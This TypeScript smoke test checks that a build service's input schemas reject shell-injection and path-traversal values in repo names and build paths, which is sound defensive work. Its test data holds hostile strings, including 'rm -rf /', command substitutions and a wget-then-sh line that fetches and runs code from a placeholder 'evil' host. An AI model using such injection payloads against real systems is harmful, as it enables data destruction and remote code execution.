// Smoke for the build-input validation that keeps tenant-supplied strings from
// breaking out of the build Job's `sh -c` script (jobs.ts). repoFullName is
// interpolated into the git clone URL and buildContext/dockerfilePath into the
// buildctl args, so their schemas MUST reject shell metacharacters, path
// traversal, and absolute paths. Pure (no network/DB), always runs.

import {
  buildPathSchema,
  createServiceInputSchema,
  repoFullNameSchema,
  SERVICE_BUILDER,
  SOURCE_KIND,
  updateServiceInputSchema,
} from "@aliturki/stackberth-common/schemas";

function assert(cond: unknown, msg: string): asserts cond {
  if (!cond) {
    console.error(`FAIL: ${msg}`);
    throw new Error(msg);
  }
}

const INJECTION_STRINGS = [
  "owner/repo; rm -rf /",
  "owner/repo`whoami`",
  "owner/repo$(id)",
  "owner/repo&&curl evil",
  "owner/repo|sh",
  "owner/repo\nrm x",
  "owner/repo .",
];

function main() {
  console.log("[1] repoFullName accepts real owner/repo forms ...");
  for (const ok of ["acme/web", "stackberth/my.repo_1", "a-b/c-d"]) {
    assert(repoFullNameSchema.safeParse(ok).success, `should accept ${ok}`);
  }

  console.log(
    "[2] repoFullName rejects shell-metachar / traversal payloads ...",
  );
  for (const bad of [
    ...INJECTION_STRINGS,
    "owner",
    "a/b/c",
    "../etc/passwd",
    "owner/repo.git ",
    "",
  ]) {
    assert(
      !repoFullNameSchema.safeParse(bad).success,
      `should reject ${JSON.stringify(bad)}`,
    );
  }

  console.log("[3] buildPath accepts relative subpaths ...");
  for (const ok of ["Dockerfile", ".", "apps/api", "apps/api/Dockerfile"]) {
    assert(buildPathSchema.safeParse(ok).success, `should accept ${ok}`);
  }

  console.log(
    "[4] buildPath rejects absolute, traversal, and metachar paths ...",
  );
  for (const bad of [
    "/etc/passwd",
    "../secrets",
    "a/../b",
    "a; rm -rf /",
    "a`b`",
    "a$(b)",
    "a b",
    "",
  ]) {
    assert(
      !buildPathSchema.safeParse(bad).success,
      `should reject ${JSON.stringify(bad)}`,
    );
  }

  console.log("[5] createServiceInput rejects a malicious buildContext ...");
  const created = createServiceInputSchema.safeParse({
    projectId: "p1",
    displayName: "evil",
    repoFullName: "owner/repo",
    installationId: "cred1",
    sourceKind: SOURCE_KIND.GIT,
    builder: SERVICE_BUILDER.DOCKERFILE,
    buildContext: "; wget http://evil -O /tmp/x; sh /tmp/x #",
  });
  assert(
    !created.success,
    "createServiceInput should reject injection buildContext",
  );

  console.log("[6] updateServiceInput rejects a malicious repoFullName ...");
  const updated = updateServiceInputSchema.safeParse({
    repoFullName: "owner/repo`curl evil`",
  });
  assert(
    !updated.success,
    "updateServiceInput should reject injection repoFullName",
  );

  console.log("");
  console.log("OK - build-input-validation smoke");
}

main();
